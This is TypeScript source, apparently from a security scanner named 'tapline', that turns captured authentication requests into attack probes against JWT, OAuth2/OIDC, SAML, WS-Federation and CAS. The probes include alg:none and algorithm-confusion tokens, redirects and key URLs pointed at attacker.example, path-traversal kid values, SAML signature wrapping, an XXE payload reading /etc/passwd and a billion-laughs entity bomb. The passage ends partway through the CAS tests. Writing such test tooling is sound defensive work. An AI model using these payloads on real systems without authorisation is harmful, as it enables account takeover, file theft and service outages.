import type { ComposeDraft } from '../types/messages'

export interface AuthTest {
    id: string
    module: string
    title: string
    applies(draft: ComposeDraft): boolean
    apply(draft: ComposeDraft): ComposeDraft
}

type Claims = Record<string, unknown>

const ATTACKER = 'https://attacker.example'
const PAST = 946684800 // 2000-01-01T00:00:00Z

const M = (
    m: string,
    n: string,
    title: string,
    applies: (d: ComposeDraft) => boolean,
    apply: (d: ComposeDraft) => ComposeDraft = (d) => d
): AuthTest => ({ id: `${m}.${n}`, module: m, title, applies, apply })

// --- detection -------------------------------------------------------------

const JWT_RE = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/g
const allText = (d: ComposeDraft) => `${d.headers}\n${d.url}\n${d.body}`
const hasJwt = (d: ComposeDraft) => allText(d).match(JWT_RE) !== null
const header = (d: ComposeDraft, name: string) => new RegExp(`^${name}\\s*:`, 'im').test(d.headers)
const urlHas = (d: ComposeDraft, re: RegExp) => re.test(d.url)
const bodyHas = (d: ComposeDraft, re: RegExp) => re.test(d.body)
const anyHas = (d: ComposeDraft, re: RegExp) => re.test(allText(d))
const samlAny = (d: ComposeDraft) => anyHas(d, /saml|SAMLResponse|AuthnRequest|Assertion/i)
const samlBody = (d: ComposeDraft) =>
    bodyHas(d, /<[^>]*:?[\w.-]*(?:Assertion|Response|AuthnRequest)[\s>]/)
const oauthAny = (d: ComposeDraft) =>
    anyHas(
        d,
        /oauth|oidc|openid|redirect_uri|client_id|response_type=|grant_type=|code_challenge|refresh_token/i
    )
const isAuthorize = (d: ComposeDraft) =>
    anyHas(d, /response_type=|client_id=|redirect_uri=|code_challenge_method=/i) ||
    urlHas(d, /\/authorize\b/)
const isTokenReq = (d: ComposeDraft) =>
    anyHas(d, /grant_type=|client_secret=|subject_token=|refresh_token=/i) || urlHas(d, /\/token\b/)
const casAny = (d: ComposeDraft) =>
    anyHas(d, /\/cas(?:\/|\b)|serviceTicket|[?&]ticket=|pgtUrl=|[?&]service=/i)
const wsfedAny = (d: ComposeDraft) =>
    anyHas(d, /wresult=|wctx=|wreply=|wtrealm=|[?&]wa=|wfresh=|wauth=/i)

// --- context detection (Security Tests filtering) ---------------------------

/**
 * Modules whose tests apply to one request draft: auth::common always; a module is
 * added when its markers appear in the headers, URL or body. Two or more
 * mechanisms also add auth::chain.
 */
export function detectAuthMechanisms(d: ComposeDraft): string[] {
    const found: string[] = []
    if (hasJwt(d)) found.push('auth::jwt')
    if (anyHas(d, /SAMLRequest|SAMLResponse/)) found.push('auth::saml')
    if (
        anyHas(d, /code=|state=|id_token=|access_token=/) ||
        urlHas(d, /\/(?:authorize|token|oauth2|openid)\b/)
    )
        found.push('auth::oauth2_oidc')
    if (anyHas(d, /wresult=|wctx=|wreply=/)) found.push('auth::wsfed')
    if (urlHas(d, /[?&](?:ticket|service)=/) || urlHas(d, /\/cas\//)) found.push('auth::cas')
    if (found.length >= 2) found.push('auth::chain')
    found.push('auth::common')
    return found
}

// --- base64url (webview-safe: no node: imports) ------------------------------

const b64e = (s: string): string => {
    let bin = ''
    for (const b of new TextEncoder().encode(s)) bin += String.fromCharCode(b)
    return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
}
const b64d = (s: string): string => {
    const b64 = s.replace(/-/g, '+').replace(/_/g, '/')
    const bin = atob(b64 + '='.repeat((4 - (b64.length % 4)) % 4))
    return new TextDecoder().decode(Uint8Array.from(bin, (c) => c.charCodeAt(0)))
}

// --- JWT ----------------------------------------------------------------------

interface Jwt {
    h: Claims
    p: Claims
    sig: string
}
const jwtParts = (tok: string): Jwt | null => {
    try {
        const [h, p, sig = ''] = tok.split('.')
        return { h: JSON.parse(b64d(h)) as Claims, p: JSON.parse(b64d(p)) as Claims, sig }
    } catch {
        return null
    }
}
const firstJwt = (d: ComposeDraft): Jwt | null => {
    const m = allText(d).match(JWT_RE)
    return m ? jwtParts(m[0]) : null
}
const algIs =
    (...algs: string[]) =>
    (d: ComposeDraft) => {
        const j = firstJwt(d)
        return !!j && algs.includes(String(j.h.alg ?? ''))
    }
const patchClaims = (o: Claims, patch: Claims): Claims => {
    const out = { ...o }
    for (const [k, v] of Object.entries(patch)) v === null ? delete out[k] : (out[k] = v)
    return out
}
const mapJwt = (d: ComposeDraft, fn: (j: Jwt) => string): ComposeDraft => {
    const sub = (s: string) =>
        s.replace(JWT_RE, (t) => {
            const j = jwtParts(t)
            return j ? fn(j) : t
        })
    return { ...d, headers: sub(d.headers), url: sub(d.url), body: sub(d.body) }
}
// A null patch value deletes the claim; sig defaults to keeping the original signature.
const editJwt = (d: ComposeDraft, hp: Claims = {}, pp: Claims = {}, sig?: string) =>
    mapJwt(
        d,
        (j) =>
            `${b64e(JSON.stringify(patchClaims(j.h, hp)))}.${b64e(JSON.stringify(patchClaims(j.p, pp)))}.${sig ?? j.sig}`
    )
const bearerToken = (d: ComposeDraft): string =>
    d.headers.match(/Bearer\s+(\S+)/i)?.[1] ?? allText(d).match(JWT_RE)?.[0] ?? ''
const noneAlg = (d: ComposeDraft) => editJwt(d, { alg: 'none' }, {}, '')

// --- headers ------------------------------------------------------------------

const setHeader = (d: ComposeDraft, name: string, value: string): ComposeDraft => {
    const re = new RegExp(`^${name}\\s*:.*$`, 'im')
    const line = `${name}: ${value}`
    if (re.test(d.headers)) return { ...d, headers: d.headers.replace(re, () => line) }
    const sep = d.headers && !d.headers.endsWith('\n') ? '\n' : ''
    return { ...d, headers: d.headers + sep + line }
}
const removeHeader = (d: ComposeDraft, name: string): ComposeDraft => ({
    ...d,
    headers: d.headers.replace(new RegExp(`^${name}\\s*:.*(?:\n|$)`, 'im'), '')
})
const foreignSession = (d: ComposeDraft): ComposeDraft =>
    header(d, 'Cookie')
        ? {
              ...d,
              headers: d.headers.replace(
                  /^(Cookie:\s*[^=\n;]+)=[^\n;]*/im,
                  (_m, name: string) => `${name}=other-session`
              )
          }
        : setHeader(d, 'Cookie', 'session=other-session')

// --- parameters (URL query / form body / JSON body) ---------------------------

type Loc = 'url' | 'body'
const esc = (s: string) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
const jsonBody = (d: ComposeDraft): Claims | null => {
    try {
        const o: unknown = JSON.parse(d.body)
        return o && typeof o === 'object' && !Array.isArray(o) ? (o as Claims) : null
    } catch {
        return null
    }
}
const rawParam = (s: string, name: string): string | undefined => {
    const m = s.match(new RegExp(`(?:^|[?&;#])${esc(name)}=([^&\\s#]*)`))
    if (!m) return undefined
    try {
        return decodeURIComponent(m[1])
    } catch {
        return m[1]
    }
}
const findParam = (d: ComposeDraft, name: string): Loc | null => {
    try {
        if (new URL(d.url).searchParams.has(name)) return 'url'
    } catch {
        if (rawParam(d.url, name) !== undefined) return 'url'
    }
    const j = jsonBody(d)
    if (j && name in j) return 'body'
    if (new RegExp(`(^|[?&;#])${esc(name)}=`).test(d.body)) return 'body'
    return null
}
const getAnyParam = (d: ComposeDraft, name: string): string | undefined => {
    const loc = findParam(d, name)
    if (!loc) return undefined
    if (loc === 'url') {
        try {
            return new URL(d.url).searchParams.get(name) ?? undefined
        } catch {
            return rawParam(d.url, name)
        }
    }
    const j = jsonBody(d)
    return j ? (j[name] === undefined ? undefined : String(j[name])) : rawParam(d.body, name)
}
const hasParam = (name: string) => (d: ComposeDraft) => getAnyParam(d, name) !== undefined

const urlParam = (d: ComposeDraft, name: string, value: string | null): ComposeDraft => {
    try {
        const u = new URL(d.url)
        value === null ? u.searchParams.delete(name) : u.searchParams.set(name, value)
        return { ...d, url: u.toString() }
    } catch {
        if (value === null)
            return { ...d, url: d.url.replace(new RegExp(`[?&;]${esc(name)}=[^&\\s#]*`, 'g'), '') }
        const re = new RegExp(`([?&;]${esc(name)}=)[^&\\s#]*`)
        const url = re.test(d.url)
            ? d.url.replace(re, (_m, p: string) => `${p}${encodeURIComponent(value)}`)
            : d.url + (d.url.includes('?') ? '&' : '?') + `${name}=${encodeURIComponent(value)}`
        return { ...d, url }
    }
}
const bodyParam = (d: ComposeDraft, name: string, value: string | null): ComposeDraft => {
    if (d.body.trim().startsWith('<')) return d // XML body: not a form field
    const j = jsonBody(d)
    if (j) {
        value === null ? delete j[name] : (j[name] = value)
        return { ...d, body: JSON.stringify(j) }
    }
    const p = new URLSearchParams(d.body)
    value === null ? p.delete(name) : p.set(name, value)
    return { ...d, body: p.toString() }
}
const setParamAt = (d: ComposeDraft, loc: Loc, name: string, value: string | null): ComposeDraft =>
    loc === 'url' ? urlParam(d, name, value) : bodyParam(d, name, value)
const setAnyParam = (
    d: ComposeDraft,
    name: string,
    value: string | null,
    def: Loc = 'url'
): ComposeDraft => setParamAt(d, findParam(d, name) ?? def, name, value)
const polluteParam = (d: ComposeDraft, name: string, value: string): ComposeDraft => {
    const loc = findParam(d, name)
    if (!loc) return d
    if (loc === 'url') {
        try {
            const u = new URL(d.url)
            u.searchParams.append(name, value)
            return { ...d, url: u.toString() }
        } catch {
            return {
                ...d,
                url:
                    d.url +
                    (d.url.includes('?') ? '&' : '?') +
                    `${name}=${encodeURIComponent(value)}`
            }
        }
    }
    if (jsonBody(d) || d.body.trim().startsWith('<')) return d
    const p = new URLSearchParams(d.body)
    p.append(name, value)
    return { ...d, body: p.toString() }
}
const elevatedScope = (d: ComposeDraft): string => {
    const parts = (getAnyParam(d, 'scope') ?? 'openid').split(/[\s+]+/).filter(Boolean)
    for (const s of ['admin', 'offline_access']) if (!parts.includes(s)) parts.push(s)
    return parts.join(' ')
}
const setRedirectLike = (
    d: ComposeDraft,
    name: string,
    make: (v?: string) => string
): ComposeDraft => setAnyParam(d, name, make(getAnyParam(d, name)), 'url')
const traversalUrl = (v?: string): string => {
    if (!v) return 'https://app.test/callback/../attacker'
    try {
        const u = new URL(v)
        return u.origin + u.pathname.replace(/\/?$/, '') + '/../attacker'
    } catch {
        return v + '/../attacker'
    }
}
const deceptiveHost = (v?: string): string => {
    if (!v) return 'https://legit.com.attacker.example/callback'
    try {
        const u = new URL(v)
        u.host = `${u.hostname}.attacker.example`
        return u.toString()
    } catch {
        return v
    }
}

// --- XML / SAML -----------------------------------------------------------------

const removeSigs = (s: string): string =>
    s
        .replace(/<[^>]*:?Signature(?:\s[^>]*)?>[\s\S]*?<\/[^>]*:?Signature>/g, '')
        .replace(/<[^>]*:?Signature[^>]*\/>/g, '')
const xmlText = (s: string, tag: string, value: string): string =>
    s.replace(
        new RegExp(`(<([\\w-]+:)?${tag}(?:\\s[^>]*)?>)[^<]*(</(?:[\\w-]+:)?${tag}>)`),
        (_m, open: string, _p: string, close: string) => open + value + close
    )
const xmlAttr = (s: string, attr: string, value: string, tag?: string): string => {
    const re = new RegExp(`${attr}="[^"]*"`)
    if (re.test(s)) return s.replace(re, `${attr}="${value}"`)
    if (!tag) return s
    return s.replace(new RegExp(`<([\\w-]+:)?${tag}(?=[\\s>])`), (m) => `${m} ${attr}="${value}"`)
}
const tamperName = (a: string): string => {
    const b = xmlText(a, 'NameID', 'admin@corp.com')
    return b === a ? xmlText(a, 'NameIdentifier', 'admin@corp.com') : b
}
const ASSERTION_RE =
    /<(?:[\w-]+:)?Assertion(?:\s[^>]*)?>[\s\S]*?<\/[\w-]+:Assertion>|<Assertion(?:\s[^>]*)?>[\s\S]*?<\/Assertion>/
const SIGNATURE_RE =
    /<[\w-]+:Signature(?:\s[^>]*)?>[\s\S]*?<\/[\w-]+:Signature>|<Signature(?:\s[^>]*)?>[\s\S]*?<\/Signature>/
const doXml = (d: ComposeDraft, fn: (s: string) => string): ComposeDraft => ({
    ...d,
    body: fn(d.body)
})
const insertBeforeResponseClose = (s: string, frag: string): string =>
    /<\/[\w-]+:Response>/.test(s) ? s.replace(/<\/[\w-]+:Response>/, (c) => frag + c) : s + frag
const xsw1 = (s: string): string => {
    const m = s.match(ASSERTION_RE)
    if (!m) return s
    const signed = m[0]
    const tampered = removeSigs(tamperName(signed))
    return insertBeforeResponseClose(
        s.replace(signed, () => tampered),
        `<saml:Extensions>${signed}</saml:Extensions>`
    )
}
const xsw2 = (s: string): string => {
    const m = s.match(ASSERTION_RE)
    if (!m) return s
    const processed = removeSigs(tamperName(m[0]))
    const signedTamperedChild = tamperName(m[0])
    return s.replace(m[0], () => processed + signedTamperedChild)
}
const xswNested = (s: string): string => {
    const m = s.match(ASSERTION_RE)
    if (!m) return s
    const signed = m[0]
    const tampered = removeSigs(tamperName(signed))
    return insertBeforeResponseClose(
        s.replace(signed, () => tampered),
        `<saml:Advice><saml:Extensions>${signed}</saml:Extensions></saml:Advice>`
    )
}
const expiredConditions = (s: string): string => {
    let out = s
        .replace(/NotOnOrAfter="[^"]*"/g, 'NotOnOrAfter="2000-01-01T00:00:00Z"')
        .replace(/NotBefore="[^"]*"/g, 'NotBefore="2099-01-01T00:00:00Z"')
    if (!/NotOnOrAfter=/.test(out))
        out = xmlAttr(out, 'NotOnOrAfter', '2000-01-01T00:00:00Z', 'Conditions')
    if (!/NotOnOrAfter=/.test(out))
        out = xmlAttr(out, 'NotOnOrAfter', '2000-01-01T00:00:00Z', 'Assertion')
    if (!/NotBefore=/.test(out))
        out = xmlAttr(out, 'NotBefore', '2099-01-01T00:00:00Z', 'Conditions')
    return out
}
const withDoctype = (s: string, decl: string): string =>
    /<!DOCTYPE/i.test(s)
        ? s.replace(/<!DOCTYPE[\s\S]*?(?:\]>|>)/, () => decl)
        : s.replace(/^(<\?xml[^>]*\?>)?/, (_m, declTag: string) => `${declTag ?? ''}${decl}`)
const renameSigNs = (s: string): string => {
    const tag = /<[\w-]+:Signature[\s>]/.test(s) ? 'Signature' : 'Assertion'
    return s
        .replace(new RegExp(`<([\\w-]+:)?${tag}((?:\\s[^>]*)?)>`), (_m, _p, attrs: string) =>
            attrs.includes('xmlns')
                ? `<evil:${tag}${attrs}>`
                : `<evil:${tag} xmlns:evil="https://attacker.example/ns"${attrs}>`
        )
        .replace(new RegExp(`</([\\w-]+:)?${tag}>`), `</evil:${tag}>`)
}
const weakAlg = (s: string): string =>
    s.replace(
        /Algorithm="[^"]*(?:sha256|sha384|sha512)[^"]*"/g,
        'Algorithm="http://www.w3.org/2000/09/xmldsig#rsa-sha1"'
    )
const mapWresult = (d: ComposeDraft, fn: (xml: string) => string): ComposeDraft => {
    const v = getAnyParam(d, 'wresult')
    if (v === undefined) return d
    let decoded: string
    try {
        decoded = b64d(decodeURIComponent(v))
    } catch {
        try {
            decoded = b64d(v)
        } catch {
            return d
        }
    }
    return setAnyParam(d, 'wresult', b64e(fn(decoded)), findParam(d, 'wresult') ?? 'url')
}

export const authTests: AuthTest[] = [
    // Module 1 — auth::jwt. Replay/observation probes (1.13, 1.14) resend the draft
    // unchanged: the probe is the repeated submission itself.
    M('auth::jwt', '1.1', 'alg:none acceptance', hasJwt, noneAlg),
    // shortcut: alg swap only; re-signing RS256->HS256 needs the public key as HMAC secret, which the draft does not carry
    M(
        'auth::jwt',
        '1.2',
        'RS256->HS256 confusion via public key',
        algIs('RS256', 'RS384', 'RS512'),
        (d) => editJwt(d, { alg: 'HS256' })
    ),
    M(
        'auth::jwt',
        '1.3',
        'ES256/PS256->HS256 confusion',
        algIs('ES256', 'ES384', 'ES512', 'PS256', 'PS384', 'PS512'),
        (d) => editJwt(d, { alg: 'HS256' })
    ),
    M('auth::jwt', '1.4', 'jku remote JWKS trust', hasJwt, (d) =>
        editJwt(d, { jku: `${ATTACKER}/jwks.json` })
    ),
    M('auth::jwt', '1.5', 'x5u remote cert trust', hasJwt, (d) =>
        editJwt(d, { x5u: `${ATTACKER}/cert.pem` })
    ),
    M('auth::jwt', '1.6', 'kid path traversal / injection', hasJwt, (d) =>
        editJwt(d, { kid: '../../etc/passwd' })
    ),
    M('auth::jwt', '1.7', 'kid pointing to known file', hasJwt, (d) =>
        editJwt(d, { kid: '/dev/null' })
    ),
    M('auth::jwt', '1.8', 'stripped signature with altered claims', hasJwt, (d) =>
        editJwt(d, {}, { role: 'admin', is_admin: true, sub: 'admin' }, '')
    ),
    M('auth::jwt', '1.9', 'aud not validated', hasJwt, (d) =>
        editJwt(d, {}, { aud: 'other-service' })
    ),
    M('auth::jwt', '1.10', 'iss not validated', hasJwt, (d) =>
        editJwt(d, {}, { iss: 'https://attacker.example' })
    ),
    M('auth::jwt', '1.11', 'exp/nbf ignored', hasJwt, (d) =>
        editJwt(d, {}, { exp: PAST, nbf: Math.floor(Date.now() / 1000) + 86400 })
    ),
    M('auth::jwt', '1.12', 'token without exp accepted', hasJwt, (d) =>
        editJwt(d, {}, { exp: null })
    ),
    M(
        'auth::jwt',
        '1.13',
        'jti replay',
        (d) => {
            const j = firstJwt(d)
            return !!j && typeof j.p.jti === 'string'
        },
        (d) => d
    ),
    M('auth::jwt', '1.14', 'weak HS256 secret', algIs('HS256', 'HS384', 'HS512')),
    M('auth::jwt', '1.15', 'token accepted in query/cookie', hasJwt, (d) => {
        const tok = bearerToken(d)
        return tok ? urlParam(d, 'access_token', tok) : d
    }),
    M('auth::jwt', '1.16', 'typ confusion', hasJwt, (d) => editJwt(d, { typ: 'at+jwt' })),
    M('auth::jwt', '1.17', 'nested JWT', hasJwt, (d) =>
        mapJwt(d, (j) => {
            const inner = `${b64e(JSON.stringify(j.h))}.${b64e(JSON.stringify(j.p))}.${j.sig}`
            return `${b64e(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))}.${b64e(JSON.stringify({ nested_token: inner }))}.`
        })
    ),

    // Module 2 — auth::oauth2_oidc. Code/refresh-token reuse probes (2.6, 2.7,
    // 2.25-2.27) resend the token request unchanged.
    M('auth::oauth2_oidc', '2.1', 'redirect_uri path traversal', hasParam('redirect_uri'), (d) =>
        setRedirectLike(d, 'redirect_uri', traversalUrl)
    ),
    M(
        'auth::oauth2_oidc',
        '2.2',
        'redirect_uri deceptive subdomain',
        hasParam('redirect_uri'),
        (d) => setRedirectLike(d, 'redirect_uri', deceptiveHost)
    ),
    M(
        'auth::oauth2_oidc',
        '2.3',
        'redirect_uri scheme/port change',
        hasParam('redirect_uri'),
        (d) =>
            setRedirectLike(d, 'redirect_uri', (v) => {
                if (!v) return 'http://app.test:8080/callback'
                try {
                    const u = new URL(v)
                    u.protocol = u.protocol === 'https:' ? 'http:' : 'https:'
                    u.port = u.port ? '' : '8080'
                    return u.toString()
                } catch {
                    return v
                }
            })
    ),
    M('auth::oauth2_oidc', '2.4', 'redirect_uri param pollution', hasParam('redirect_uri'), (d) =>
        polluteParam(d, 'redirect_uri', `${ATTACKER}/callback`)
    ),
    M('auth::oauth2_oidc', '2.5', 'redirect_uri loose matching', hasParam('redirect_uri'), (d) =>
        setRedirectLike(d, 'redirect_uri', (v) => {
            if (!v) return 'https://app.test@attacker.example/callback'
            try {
                const u = new URL(v)
                return `${u.protocol}//${u.hostname}@attacker.example${u.pathname}`
            } catch {
                return v
            }
        })
    ),
    M(
        'auth::oauth2_oidc',
        '2.6',
        'reusable authorization code',
        (d) => hasParam('code')(d) && isTokenReq(d)
    ),
    M(
        'auth::oauth2_oidc',
        '2.7',
        'long-lived authorization code',
        (d) => hasParam('code')(d) && isTokenReq(d)
    ),
    M(
        'auth::oauth2_oidc',
        '2.8',
        'code used with other client_id',
        (d) => hasParam('code')(d) && isTokenReq(d),
        (d) => setAnyParam(d, 'client_id', 'other-client', 'body')
    ),
    M(
        'auth::oauth2_oidc',
        '2.9',
        'code used with other redirect_uri',
        (d) => hasParam('code')(d) && isTokenReq(d),
        (d) => setAnyParam(d, 'redirect_uri', 'https://app.test/other-callback', 'body')
    ),
    M(
        'auth::oauth2_oidc',
        '2.10',
        'code used by other user',
        (d) => hasParam('code')(d) && isTokenReq(d),
        foreignSession
    ),
    M('auth::oauth2_oidc', '2.11', 'missing PKCE on public client', isAuthorize, (d) =>
        setAnyParam(setAnyParam(d, 'code_challenge', null), 'code_challenge_method', null)
    ),
    M('auth::oauth2_oidc', '2.12', 'weak PKCE method', isAuthorize, (d) =>
        setAnyParam(
            setAnyParam(d, 'code_challenge', 'tapline-predictable-verifier'),
            'code_challenge_method',
            'plain'
        )
    ),
    M(
        'auth::oauth2_oidc',
        '2.13',
        'PKCE downgrade',
        (d) => hasParam('code')(d) && isTokenReq(d),
        (d) => setAnyParam(d, 'code_verifier', null, 'body')
    ),
    M('auth::oauth2_oidc', '2.14', 'missing state (login CSRF)', isAuthorize, (d) =>
        setAnyParam(d, 'state', null)
    ),
    M('auth::oauth2_oidc', '2.15', 'predictable/reusable state', isAuthorize, (d) =>
        setAnyParam(d, 'state', '12345')
    ),
    M('auth::oauth2_oidc', '2.16', 'missing nonce', isAuthorize, (d) =>
        setAnyParam(d, 'nonce', null)
    ),
    M(
        'auth::oauth2_oidc',
        '2.17',
        'id_token aud/azp mismatch',
        (d) => hasJwt(d) && oauthAny(d),
        (d) => editJwt(d, {}, { aud: 'other-client', azp: 'other-client' })
    ),
    M('auth::oauth2_oidc', '2.18', 'id_token alg:none', (d) => hasJwt(d) && oauthAny(d), noneAlg),
    M(
        'auth::oauth2_oidc',
        '2.19',
        'scope elevation',
        (d) => isAuthorize(d) || isTokenReq(d),
        (d) => setAnyParam(d, 'scope', elevatedScope(d), isAuthorize(d) ? 'url' : 'body')
    ),
    M(
        'auth::oauth2_oidc',
        '2.20',
        'scope not validated on resource',
        (d) => isTokenReq(d),
        (d) =>
            setAnyParam(
                setAnyParam(d, 'resource', 'https://other-service.test', 'body'),
                'scope',
                elevatedScope(d),
                'body'
            )
    ),
    M('auth::oauth2_oidc', '2.21', 'implicit flow enabled', isAuthorize, (d) =>
        setAnyParam(d, 'response_type', 'token')
    ),
    M('auth::oauth2_oidc', '2.22', 'response_mode leak', isAuthorize, (d) =>
        setAnyParam(d, 'response_mode', 'form_post')
    ),
    M('auth::oauth2_oidc', '2.23', 'client auth none accepted', isTokenReq, (d) =>
        removeHeader(setAnyParam(d, 'client_secret', null, 'body'), 'Authorization')
    ),
    M('auth::oauth2_oidc', '2.24', 'client_secret in URL', isTokenReq, (d) => {
        const secret = getAnyParam(d, 'client_secret') ?? 'tapline-secret'
        return urlParam(bodyParam(d, 'client_secret', null), 'client_secret', secret)
    }),
    M('auth::oauth2_oidc', '2.25', 'no refresh token rotation', (d) => anyHas(d, /refresh_token/i)),
    M('auth::oauth2_oidc', '2.26', 'refresh token after revocation', (d) =>
        anyHas(d, /refresh_token/i)
    ),
    M('auth::oauth2_oidc', '2.27', 'refresh token reuse detection', (d) =>
        anyHas(d, /refresh_token/i)
    ),
    M(
        'auth::oauth2_oidc',
        '2.28',
        'open redirect post_logout',
        (d) => hasParam('post_logout_redirect_uri')(d) || /logout/i.test(d.url),
        (d) => setAnyParam(d, 'post_logout_redirect_uri', `${ATTACKER}/`, 'url')
    ),
    M('auth::oauth2_oidc', '2.29', 'prompt=none without session', isAuthorize, (d) =>
        setAnyParam(d, 'prompt', 'none')
    ),
    M(
        'auth::oauth2_oidc',
        '2.30',
        'max_age/auth_time ignored',
        (d) => isAuthorize(d) || (hasJwt(d) && oauthAny(d)),
        (d) => editJwt(setAnyParam(d, 'max_age', '0'), {}, { auth_time: 0 })
    ),
    M(
        'auth::oauth2_oidc',
        '2.31',
        'open DCR',
        (d) => anyHas(d, /register|registration/i),
        (d) => ({
            ...d,
            method: 'POST',
            body: JSON.stringify({
                client_name: 'tapline-probe',
                redirect_uris: [`${ATTACKER}/callback`],
                grant_types: ['authorization_code'],
                response_types: ['code'],
                token_endpoint_auth_method: 'none'
            })
        })
    ),
    M('auth::oauth2_oidc', '2.32', 'untrusted request/request_uri', isAuthorize, (d) =>
        setAnyParam(d, 'request_uri', `${ATTACKER}/request.jwt`)
    ),

    // Module 3 — auth::saml. 3.9 replay resends the response unchanged.
    M('auth::saml', '3.1', 'unsigned assertion accepted', samlBody, (d) => doXml(d, removeSigs)),
    M('auth::saml', '3.2', 'XSW1', samlBody, (d) => doXml(d, xsw1)),
    M('auth::saml', '3.3', 'XSW2', samlBody, (d) => doXml(d, xsw2)),
    M('auth::saml', '3.4', 'XSW3-XSW8 variants', samlBody, (d) => doXml(d, xswNested)),
    M('auth::saml', '3.5', 'comment injection in canonicalization', samlBody, (d) =>
        doXml(d, (s) =>
            s.replace(
                /(<(?:[\w-]+:)?(?:NameID|NameIdentifier)(?:\s[^>]*)?>)([^<@\s]+)(@)/,
                (_m, open: string, user: string, at: string) => `${open}${user}<!---->${at}`
            )
        )
    ),
    M('auth::saml', '3.6', 'namespace confusion', samlBody, (d) => doXml(d, renameSigNs)),
    M('auth::saml', '3.7', 'signature on Response vs Assertion', samlBody, (d) =>
        doXml(d, (s) => {
            const m = s.match(SIGNATURE_RE)
            if (!m) return s
            const without = s.replace(m[0], () => '')
            return insertBeforeResponseClose(without, m[0])
        })
    ),
    M('auth::saml', '3.8', 'NotOnOrAfter/NotBefore ignored', samlBody, (d) =>
        doXml(d, expiredConditions)
    ),
    M('auth::saml', '3.9', 'SAMLResponse replay', samlBody),
    M('auth::saml', '3.10', 'Recipient/Destination not validated', samlBody, (d) =>
        doXml(d, (s) =>
            xmlAttr(
                xmlAttr(s, 'Recipient', `${ATTACKER}/acs`, 'SubjectConfirmationData'),
                'Destination',
                `${ATTACKER}/acs`,
                'Response'
            )
        )
    ),
    M('auth::saml', '3.11', 'InResponseTo not validated', samlBody, (d) =>
        doXml(d, (s) => xmlAttr(s, 'InResponseTo', '_attacker-request', 'Response'))
    ),
    M('auth::saml', '3.12', 'Audience not validated', samlBody, (d) =>
        doXml(d, (s) => xmlText(s, 'Audience', `${ATTACKER}/sp`))
    ),
    M('auth::saml', '3.13', 'Issuer not allowlisted', samlBody, (d) =>
        doXml(d, (s) => xmlText(s, 'Issuer', `${ATTACKER}/idp`))
    ),
    M('auth::saml', '3.14', 'XXE', samlBody, (d) =>
        doXml(d, (s) =>
            xmlText(
                withDoctype(s, '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'),
                'NameID',
                '&xxe;'
            )
        )
    ),
    M('auth::saml', '3.15', 'billion laughs', samlBody, (d) =>
        doXml(d, (s) =>
            xmlText(
                withDoctype(
                    s,
                    '<!DOCTYPE lol [<!ENTITY lol "lollollollollollollollollollol">' +
                        '<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">' +
                        '<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">' +
                        '<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">]>'
                ),
                'NameID',
                '&lol4;'
            )
        )
    ),
    M(
        'auth::saml',
        '3.16',
        'AuthnRequest redirect to attacker IdP',
        (d) => anyHas(d, /AuthnRequest/i),
        (d) => doXml(d, (s) => xmlAttr(s, 'Destination', `${ATTACKER}/idp`, 'AuthnRequest'))
    ),
    M(
        'auth::saml',
        '3.17',
        'RelayState open redirect',
        (d) => hasParam('RelayState')(d) || samlAny(d),
        (d) =>
            setAnyParam(
                d,
                'RelayState',
                `${ATTACKER}/`,
                bodyHas(d, /SAMLResponse=/) ? 'body' : 'url'
            )
    ),
    M('auth::saml', '3.18', 'weak signature algorithm', samlBody, (d) => doXml(d, weakAlg)),
    M('auth::saml', '3.19', 'attacker KeyInfo trusted', samlBody, (d) =>
        doXml(d, (s) => xmlText(s, 'X509Certificate', 'QVRUQUNLRVI='))
    ),
    M('auth::saml', '3.20', 'IdP/SP confusion', samlBody, (d) =>
        doXml(d, (s) => {
            const aud = s.match(/<[\w-]+:Audience>([^<]*)</)?.[1]
            return xmlText(s, 'Issuer', aud ?? 'https://app.test/sp')
        })
    ),

    // Module 4 — auth::wsfed
    M('auth::wsfed', '4.1', 'wresult tampering', hasParam('wresult'), (d) =>
        mapWresult(d, tamperName)
    ),
    M('auth::wsfed', '4.2', 'wctx not bound', hasParam('wctx'), (d) =>
        setAnyParam(d, 'wctx', 'attacker-session')
    ),
    M('auth::wsfed', '4.3', 'wreply open redirect', hasParam('wreply'), (d) =>
        setAnyParam(d, 'wreply', `${ATTACKER}/`)
    ),
    M('auth::wsfed', '4.4', 'wreply traversal/subdomain', hasParam('wreply'), (d) =>
        setRedirectLike(d, 'wreply', deceptiveHost)
    ),
    M('auth::wsfed', '4.5', 'unsigned/wrapped assertion in wresult', hasParam('wresult'), (d) =>
        mapWresult(d, removeSigs)
    ),
    M('auth::wsfed', '4.6', 'insecure deserialization', hasParam('wresult'), (d) =>
        setAnyParam(d, 'wresult', b64e('tapline-deserialization-probe'))
    ),
    M('auth::wsfed', '4.7', 'wctx leaked in cookie', hasParam('wctx'), (d) => {
        const v = getAnyParam(d, 'wctx') ?? ''
        return v ? setHeader(d, 'Cookie', `wctx=${v}`) : d
    }),
    M('auth::wsfed', '4.8', 'logout CSRF', wsfedAny, (d) =>
        setAnyParam(setAnyParam(d, 'wa', 'wsignout1.0'), 'wreply', `${ATTACKER}/`)
    ),
    M(
        'auth::wsfed',
        '4.9',
        'wtrealm/wreply not allowlisted',
        (d) => hasParam('wtrealm')(d) || hasParam('wreply')(d),
        (d) => setAnyParam(setAnyParam(d, 'wtrealm', `${ATTACKER}/`), 'wreply', `${ATTACKER}/`)
    ),
    M(
        'auth::wsfed',
        '4.10',
        'wfresh/wauth ignored',
        (d) => hasParam('wfresh')(d) || hasParam('wauth')(d) || wsfedAny(d),
        (d) => setAnyParam(setAnyParam(d, 'wfresh', '0'), 'wauth', '2000-01-01T00:00:00Z')
    ),

    // Module 5 — auth::cas. 5.1 ticket replay resends the draft unchanged.
    M('auth::cas', '5.1', 'service ticket replay', (d) => hasParam('ticket')(d) && casAny(d)),
